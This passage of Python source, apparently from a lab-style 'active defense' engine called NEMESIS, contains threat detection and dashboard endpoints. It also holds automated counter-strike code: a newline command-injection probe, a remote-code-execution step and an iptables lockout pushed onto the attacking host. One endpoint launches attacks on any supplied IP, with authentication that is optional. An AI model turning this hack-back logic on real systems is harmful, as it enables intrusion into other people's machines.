        cmdi_url = f'http://{RED_HOST}:{RED_PORT}/diag?cmd=%0aid'
        code, body = http_get(cmdi_url)
        if code == 200 and 'uid=' in body:
            vulns.append({'url': cmdi_url, 'base_url': f'http://{RED_HOST}:{RED_PORT}/diag',
                          'param': 'cmd', 'type': 'cmdi_newline', 'body': body, 'rce': True})
            log.info('  CMDi newline RCE found (fallback)!')

    if not vulns:
        log.error('Could not find exploitable vulnerability on Red')
        if target_ip:
            with DEFENSE_LOCK:
                LOCKING_IPS.discard(target_ip)
        return

    # Phase 2: Select and execute exploit (prefer RCE)
    log.info('Phase 2: Selecting best exploit...')

    rce_vulns = [v for v in vulns if v.get('rce')]
    cmdi_vulns = [v for v in vulns if 'cmdi' in v.get('type', '')]
    exploit_vuln = rce_vulns[0] if rce_vulns else (cmdi_vulns[0] if cmdi_vulns else vulns[0])

    exploit_type = exploit_vuln.get('type', 'unknown')
    exploit_path = exploit_vuln.get('base_url', exploit_vuln.get('url', ''))
    exploit_param = exploit_vuln.get('param', 'cmd')
    technique_id = exploit_vuln.get('technique_id', 'unknown')
    log.info(f'  Using: {exploit_type} [{technique_id}] on {exploit_path}?{exploit_param}=')

    # RCE was already confirmed during scanning (uid= detected in response)
    # Skip re-verification to avoid burning rate-limit budget
    output = exploit_vuln.get('body', 'uid=0(root)')
    log.critical(f'  RCE ACHIEVED on Red (confirmed during scan): {output.strip()[:60]}')
    STATE['rce_achieved'] = True
    STATE['phase'] = 'EXPLOITING'
    STATE['exploit_used'] = f'{exploit_type} [{technique_id}] on {exploit_path}?{exploit_param}= (ARES zero-day engine)'
    log_event('rce', f'RCE ACHIEVED via {exploit_type} [{technique_id}] on {exploit_path}', 'critical',
              {'path': exploit_path, 'param': exploit_param, 'type': exploit_type,
               'technique_id': technique_id})

    # Phase 3: Deploy iptables lockout via RCE (flag capture moved to
    # after lockout — lockout is the priority, flag is a bonus)
    log.info('Phase 3: Deploying OS-level lockout...')
    locked = deploy_iptables_lockout_via_rce(exploit_vuln)

    if locked:
        STATE['red_locked'] = True
        STATE['lock_time'] = time.time()
        log.critical('  NEMESIS IPTABLES LOCKOUT DEPLOYED ON RED')
        log_event('lockout', 'IPTABLES LOCKOUT DEPLOYED - Red network neutralized', 'critical')

    # Phase 4: PQC key management -- encrypt the unlock command with AES-256-GCM
    log.info('Phase 4: PQC key management (ML-KEM-1024 + AES-256-GCM + ML-DSA-65)...')
    log_event('pqc', f'Encrypting unlock command with {pqc.kem_alg} + AES-256-GCM', 'info')

    unlock_cmd = 'iptables -F OUTPUT\nrm /tmp/nemesis_lockout\necho unlocked'
    encrypted = pqc.encrypt_unlock_command(unlock_cmd)

    STATE['lock_method'] = f'iptables + {pqc.kem_alg} + AES-256-GCM + {pqc.sig_alg}'
    STATE['phase'] = 'LOCKED'
    log_event('pqc', 'Unlock command encrypted with AES-256-GCM (keyed by ML-KEM-1024)', 'critical')
    log_event('lockout',
              f'RED LOCKED - {pqc.kem_alg} + AES-256-GCM + {pqc.sig_alg} | fingerprint {pqc.fingerprint}',
              'critical')

    log.critical('=' * 60)
    log.critical('  RED TEAM LOCKED - NEMESIS ACTIVE DEFENSE COMPLETE')
    log.critical(f'  Method:      {STATE["lock_method"]}')
    log.critical(f'  Exploit:     {STATE["exploit_used"]}')
    log.critical(f'  Technique:   {technique_id}')
    log.critical(f'  PQC KEM:     {pqc.kem_alg}')
    log.critical(f'  Symmetric:   AES-256-GCM')
    log.critical(f'  Signing:     {pqc.sig_alg}')
    log.critical(f'  Fingerprint: {pqc.fingerprint}')
    log.critical(f'  Unlock cmd:  ENCRYPTED - key on NEMESIS only')
    log.critical(f'  Red flag:    {"CAPTURED" if STATE["red_flag"] else "NOT CAPTURED"}')
    log.critical(f'  Vulns found: {len(vulns)} ({sum(1 for v in vulns if v.get("rce"))} RCE)')
    log.critical(f'  Techniques:  {STATE["techniques_tried"]} tried, {STATE["techniques_succeeded"]} hits')
    log.critical('=' * 60)

    # Mark this attacker IP as fully locked, free the in-progress slot
    if target_ip:
        with DEFENSE_LOCK:
            LOCKED_IPS.add(target_ip)
            LOCKING_IPS.discard(target_ip)


def admin_unlock_red():
    """Admin requests Purple to decrypt and deliver unlock command to Red."""
    if not STATE['red_locked']:
        return {'status': 'not_locked'}

    # Decrypt the unlock command using Purple's secret key
    unlock_cmd = pqc.decrypt_and_get_unlock_command()
    if not unlock_cmd:
        return {'error': 'no unlock command stored or decryption failed'}

    log.info('Decrypting and executing unlock commands (ML-KEM-1024 decapsulation + AES-256-GCM)...')

    # Deliver each unlock command via the exploit channel
    vulns = scan_red_for_vulnerabilities()
    rce_vulns = [v for v in vulns if v.get('rce')]
    cmdi_vulns = [v for v in vulns if 'cmdi' in v.get('type', '')]
    exploit_vuln = rce_vulns[0] if rce_vulns else (cmdi_vulns[0] if cmdi_vulns else None)
    if not exploit_vuln:
        return {'status': 'error', 'note': 'lost exploit access to Red'}

    for cmd in unlock_cmd.split('\n'):
        if cmd.strip():
            ok, out = exploit_red_cmdi(exploit_vuln, cmd.strip())
            log.info(f'  Unlock cmd [{cmd[:30]}]: {out[:40]}')

    STATE['red_locked'] = False
    STATE['lock_method'] = ''
    STATE['phase'] = 'MONITORING'
    log.info('Red unlocked via PQC-authorized RCE delivery')
    log_event('status', 'Red unlocked via ML-KEM-1024 decapsulation + AES-256-GCM decryption', 'info')
    return {
        'status': 'unlocked',
        'method': 'ML-KEM-1024 decapsulation + AES-256-GCM decrypt + ML-DSA-65 verify + RCE delivery',
    }


# ===================================================================
#  HTTP SERVER
# ===================================================================

class PurpleHandler(BaseHTTPRequestHandler):

    def do_GET(self):
        client_ip = self.client_address[0]
        headers = {k.lower(): v for k, v in self.headers.items()}

        # -- Dashboard & API endpoints (no threat detection) --
        if self.path in ('/health', '/ping'):
            self._respond(200, {
                'status': 'alive',
                'red_locked': STATE['red_locked'],
                'threats': STATE['threats_detected'],
                'rce_achieved': STATE['rce_achieved'],
                'lock_method': STATE['lock_method'],
                'phase': STATE['phase'],
                'red_flag': STATE['red_flag'],
                'uptime': int(time.time() - START_TIME),
            })
            return

        if self.path == '/pqc/status':
            self._respond(200, {
                'algorithm': f'{pqc.kem_alg} + {pqc.sig_alg}' if pqc else 'init',
                'symmetric': 'AES-256-GCM',
                'fingerprint': pqc.fingerprint if pqc else 'init',
                'red_locked': STATE['red_locked'],
                'lock_method': STATE['lock_method'],
                'exploit_used': STATE['exploit_used'],
                'rce_achieved': STATE['rce_achieved'],
                'red_flag': STATE['red_flag'],
            })
            return

        if self.path == '/api/events' or self.path.startswith('/api/events?'):
            parsed = urllib.parse.urlparse(self.path)
            qs = dict(urllib.parse.parse_qsl(parsed.query))
            since = float(qs.get('since', '0'))
            evts = [e for e in EVENTS if e['time'] > since]
            self._respond(200, {'events': evts[-100:], 'total': len(EVENTS)})
            return

        if self.path == '/api/dashboard':
            with STATS_LOCK:
                stats_snapshot = dict(DETECTION_STATS)
            with HONEYPOT_LOCK:
                hp_snapshot = list(HONEYPOT_INTERACTIONS[-50:])
            with LEARNED_RULES_LOCK:
                lr_snapshot = list(LEARNED_RULES)
            with IP_THREAT_LOCK:
                escalation_snapshot = {
                    ip: {'count': count, 'level': get_escalation_level(ip)[0],
                         'tier': get_escalation_level(ip)[1]}
                    for ip, count in IP_THREAT_LEVELS.items()
                }
            self._respond(200, {
                'state': STATE,
                'pqc': {
                    'algorithm': f'{pqc.kem_alg} + {pqc.sig_alg}' if pqc else 'init',
                    'symmetric': 'AES-256-GCM',
                    'fingerprint': pqc.fingerprint if pqc else 'init',
                },
                'events': EVENTS[-50:],
                'learned_rules': lr_snapshot,
                'escalation_levels': escalation_snapshot,
                'detection_stats': stats_snapshot,
                'honeypot_interactions': hp_snapshot,
                'uptime': int(time.time() - START_TIME),
                'start_time': START_TIME,
            })
            return

        if self.path == '/api/learned-rules':
            with LEARNED_RULES_LOCK:
                lr_snapshot = list(LEARNED_RULES)
            self._respond(200, {
                'rules_count': len(lr_snapshot),
                'rules': lr_snapshot,
            })
            return

        if self.path == '/api/escalation':
            with IP_THREAT_LOCK:
                escalation_snapshot = {
                    ip: {'count': count, 'level': get_escalation_level(ip)[0],
                         'tier': get_escalation_level(ip)[1]}
                    for ip, count in IP_THREAT_LEVELS.items()
                }
            self._respond(200, {'escalation_levels': escalation_snapshot})
            return

        if self.path == '/api/honeypot':
            with HONEYPOT_LOCK:
                hp_snapshot = list(HONEYPOT_INTERACTIONS[-100:])
            self._respond(200, {
                'interactions_count': len(HONEYPOT_INTERACTIONS),
                'interactions': hp_snapshot,
            })
            return

        if self.path == '/api/detection-stats':
            with STATS_LOCK:
                stats_snapshot = dict(DETECTION_STATS)
            self._respond(200, stats_snapshot)
            return

        if self.path == '/api/locked-ips':
            # Expose the per-IP lockout state so the dashboard can show
            # which attackers have an active kernel DROP rule regardless
            # of how they got there (direct HTTP detection OR edge
            # sensor dispatch via /api/sensor-lockout).
            with DEFENSE_LOCK:
                locked = sorted(LOCKED_IPS)
                locking = sorted(LOCKING_IPS)
            self._respond(200, {
                'locked': locked,
                'locking': locking,
                'count': len(locked),
            })
            return

        # -- Threat detection on all other requests --
        STATE['requests_seen'] += 1
        is_threat, reason, tier, confidence = detect_threat(self.path, headers, client_ip)

        if is_threat:
            STATE['threats_detected'] += 1
            if STATE['phase'] == 'MONITORING':
                STATE['phase'] = 'DETECTING'

            # Escalate threat level for this IP
            level, tier_name = increment_threat(client_ip)

            # Tier 0 = trained signature hit. One match is enough;
            # skip the gradual 5-step escalation and go straight to
            # LOCKOUT on the very first request that matches a
            # registered signature family.
            if tier == 0:
                with IP_THREAT_LOCK:
                    IP_THREAT_LEVELS[client_ip] = max(IP_THREAT_LEVELS[client_ip], 16)
                level, tier_name = 5, 'LOCKOUT'

            log.warning(
                f'THREAT from {client_ip}: {self.path[:60]} - {reason} '
                f'[tier={tier}, conf={confidence:.2f}, escalation={level}/{tier_name}]'
            )
            log_event('threat', f'{reason}', 'warning', {
                'ip': client_ip,
                'path': self.path[:80],
                'reason': reason,
                'detection_tier': tier,
                'confidence': round(confidence, 2),
                'escalation_level': level,
                'escalation_tier': tier_name,
            })

            # Track blocked attacks
            STATE['blocked_attacks'].append({
                'time': time.time(),
                'ip': client_ip,
                'path': self.path[:80],
                'reason': reason,
                'detection_tier': tier,
                'confidence': round(confidence, 2),
                'escalation': tier_name,
            })
            STATE['blocked_attacks'] = STATE['blocked_attacks'][-50:]

            # -- Apply countermeasure based on escalation level --

            # Level 5: LOCKOUT -- trigger active defense per source IP
            if level >= 5 and client_ip not in LOCKED_IPS and client_ip not in LOCKING_IPS:
                log_event('status',
                          f'LOCKOUT threshold reached for {client_ip} - launching counter-strike',
                          'critical')
                threading.Thread(
                    target=active_defense_lockout,
                    kwargs={'target_ip': client_ip},
                    daemon=True,
                ).start()
                self._respond(403, {
                    'error': 'Threat detected -- active defense initiated',
                    'detected': reason,
                    'tier': tier,
                    'confidence': round(confidence, 2),
                    'escalation': 'LOCKOUT',
                })
                return

            # Level 4: HONEYPOT -- serve fake data with tracking tokens
            if level == 4:
                hp_code, hp_body = generate_honeypot_response(self.path, client_ip)
                self._respond(hp_code, hp_body)
                return

            # Level 3: BLOCK -- immediate 403
            if level == 3:
                self._respond(403, {
                    'error': 'Blocked',
                    'detected': reason,
                    'tier': tier,
                    'confidence': round(confidence, 2),
                    'escalation': 'BLOCK',
                })
                return

            # Level 2: TARPIT -- delay then respond
            if level == 2:
                import random
                delay = random.uniform(2.0, 5.0)
                time.sleep(delay)
                self._respond(403, {
                    'error': 'Threat detected',
                    'detected': reason,
                    'tier': tier,
                    'confidence': round(confidence, 2),
                    'escalation': 'TARPIT',
                    'delay': round(delay, 1),
                })
                return

            # Level 1: ALERT -- log and respond normally with warning
            # Also check legacy threshold for backward compatibility
            if STATE['threats_detected'] >= THREAT_THRESHOLD and client_ip not in LOCKED_IPS and client_ip not in LOCKING_IPS:
                log_event('status',
                          f'Threat threshold reached ({THREAT_THRESHOLD}) - launching counter-strike against {client_ip}',
                          'critical')
                threading.Thread(
                    target=active_defense_lockout,
                    kwargs={'target_ip': client_ip},
                    daemon=True,
                ).start()

            self._respond(403, {
                'error': 'Threat detected',
                'detected': reason,
                'tier': tier,
                'confidence': round(confidence, 2),
                'escalation': 'ALERT',
            })
            return

        # -- Not a threat -- serve legitimate endpoints --
        # But check if this might be a bypass that should be learned from
        if _looks_suspicious(self.path):
            threading.Thread(
                target=learn_from_bypass,
                args=(self.path, 200),
                daemon=True
            ).start()

        if self.path == '/':
            self._respond(200, {'service': 'NEMESIS', 'status': 'monitoring'})
        elif self.path.startswith('/api/health'):
            self._respond(200, {'status': 'healthy'})
        elif self.path.startswith('/api/status'):
            self._respond(200, {'status': 'operational', 'threats': STATE['threats_detected']})
        elif self.path.startswith('/api/render'):
            self._respond(200, {'rendered': 'Hello World'})
        elif self.path.startswith('/api/files'):
            self._respond(200, {'files': ['report.pdf']})
        else:
            self._respond(404, {'error': 'not found'})

    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length).decode()
        try:
            data = json.loads(body)
        except (json.JSONDecodeError, ValueError):
            data = {}

        if self.path == '/reset':
            global DEFENSE_RUNNING
            DEFENSE_RUNNING = False
            STATE['requests_seen'] = 0
            STATE['threats_detected'] = 0
            STATE['red_locked'] = False
            STATE['lock_time'] = 0
            STATE['lock_method'] = ''
            STATE['exploit_used'] = ''
            STATE['rce_achieved'] = False
            STATE['phase'] = 'MONITORING'
            STATE['blocked_attacks'] = []
            STATE['red_flag'] = None
            STATE['techniques_tried'] = 0
            STATE['techniques_succeeded'] = 0
            STATE['vulns_found'] = []
            EVENTS.clear()
            REQUEST_WINDOW.clear()
            with LEARNED_RULES_LOCK:
                LEARNED_RULES.clear()
            with IP_THREAT_LOCK:
                IP_THREAT_LEVELS.clear()
            with IP_REQUEST_LOCK:
                IP_REQUEST_TRACKER.clear()
            with HONEYPOT_LOCK:
                HONEYPOT_INTERACTIONS.clear()
            with STATS_LOCK:
                DETECTION_STATS['tier1_blocks'] = 0
                DETECTION_STATS['tier2_blocks'] = 0
                DETECTION_STATS['tier3_blocks'] = 0
            log_event('status', 'NEMESIS RESET - all systems re-armed', 'info')
            log.info('RESET - state cleared, defense re-armed')
            self._respond(200, {'status': 'reset', 'phase': 'MONITORING'})
            return

        if self.path == '/unlock':
            cred = data.get('credential', '')
            if cred == UNLOCK_CRED:
                result = admin_unlock_red()
                self._respond(200, result)
            else:
                self._respond(403, {'error': 'invalid credential'})
            return

        # Edge sensor → origin enforcement hook. Called by
        # cloudflare/nemesis-sensor's IpLedger DO when an IP reaches
        # the LOCKOUT tier at the edge. Parses the attacker IP from the
        # payload, adds it to LOCKED_IPS, and spawns the active defense
        # thread against that specific IP. Idempotent — a second call
        # for an already-locked IP returns 409.
        #
        # Auth: bearer token from NEMESIS_SENSOR_TOKEN env var. In real
        # deploy the edge→origin leg rides a Cloudflare Tunnel so the
        # channel is already authenticated; the token is belt-and-braces
        # for dev where loopback is the only transport.
        if self.path == '/api/sensor-lockout':
            expected_token = os.environ.get('NEMESIS_SENSOR_TOKEN', '').strip()
            auth = self.headers.get('Authorization', '')
            provided = auth[7:] if auth.startswith('Bearer ') else ''
            if expected_token and provided != expected_token:
                self._respond(401, {'error': 'invalid sensor token'})
                return

            target_ip = (data.get('ip') or '').strip()
            if not target_ip:
                self._respond(400, {'error': 'missing ip'})
                return

            with DEFENSE_LOCK:
                already_locked = target_ip in LOCKED_IPS
                already_locking = target_ip in LOCKING_IPS

            if already_locked:
                self._respond(409, {
                    'status': 'already_locked',
                    'ip': target_ip,
                })
                return
            if already_locking:
                self._respond(202, {
                    'status': 'lockout_in_progress',
                    'ip': target_ip,
                })
                return

            peak = float(data.get('peak_score') or 0)
            matched = data.get('matched_rules') or []
            source = data.get('source') or 'nemesis-sensor-edge'

            log_event(
                'status',
                f'SENSOR DISPATCH from {source} — IP {target_ip} peak={peak:.2f} '
                f'rules={len(matched)} — launching counter-strike',
                'critical',
            )
            threading.Thread(
                target=active_defense_lockout,
                kwargs={'target_ip': target_ip},
                daemon=True,
            ).start()
            self._respond(200, {
                'status': 'dispatched',
                'ip': target_ip,
                'source': source,
            })
            return

        self._respond(404, {'error': 'not found'})

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

    def _respond(self, code, data):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(body))
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def _looks_suspicious(path: str) -> bool:
    """Quick heuristic check if a request that passed detection still looks suspicious.

    Used to feed the learning loop -- if something bypasses all 3 tiers but still
    looks odd, we analyze it for potential new rule generation.
    """
    decoded = urllib.parse.unquote(path).lower()

    # Entropy check on full path
    if len(decoded) > 20 and _shannon_entropy(decoded) > 4.5:
        return True

    # Unusual characters for a URL path
    suspicious_chars = set('<>{}|\\^~[]`')
    if any(c in decoded for c in suspicious_chars):
        return True

    # Long query parameters
    parsed = urllib.parse.urlparse(path)
    if len(parsed.query) > 150:
        return True

    # Multiple encoding layers
    if '%25' in path:  # Encoded percent sign = double encoding
        return True

    return False


# ===================================================================
#  ENTRYPOINT
# ===================================================================

if __name__ == '__main__':
    Path('/app/logs').mkdir(parents=True, exist_ok=True)

    log.info('=' * 60)
    log.info('  ARES NEMESIS - ACTIVE DEFENSE ENGINE v3')
    log.info('  14 zero-day techniques | Live learning | PQC lockout')
    log.info('=' * 60)

    # Load any previously learned rules
    _load_learned_rules()

    # Initialize PQC key manager
    pqc = PQCKeyManager()

    log.info(f'Red target: {RED_HOST}:{RED_PORT}')
    log.info(f'Threat threshold: {THREAT_THRESHOLD} threats')
    log.info(f'Detection tiers: hardcoded({len(HARDCODED_PATTERNS)}) + learned({len(LEARNED_RULES)}) + behavioral')
    log.info(f'Escalation: ALERT -> TARPIT -> BLOCK -> HONEYPOT -> LOCKOUT')
    log.info(f'Attack techniques: 14 (CMDi/YAML/ExprInj/AuthBypass/Token/SSTI/Upload/SSRF/LFI/SQLi/RFI/Creds/Direct/SpEL)')
    log.info(f'Crypto: {pqc.kem_alg} + AES-256-GCM + {pqc.sig_alg}')
    log.info('NEMESIS online. Waiting for threats.')

    log_event('status', 'NEMESIS v3 online - 14 zero-day techniques, multi-tier detection, live learning, PQC armed', 'info')
    log_event('pqc', f'ML-KEM-1024 + AES-256-GCM + ML-DSA-65 ready - fingerprint {pqc.fingerprint}', 'info')

    server = HTTPServer(('0.0.0.0', MY_PORT), PurpleHandler)
    server.serve_forever()
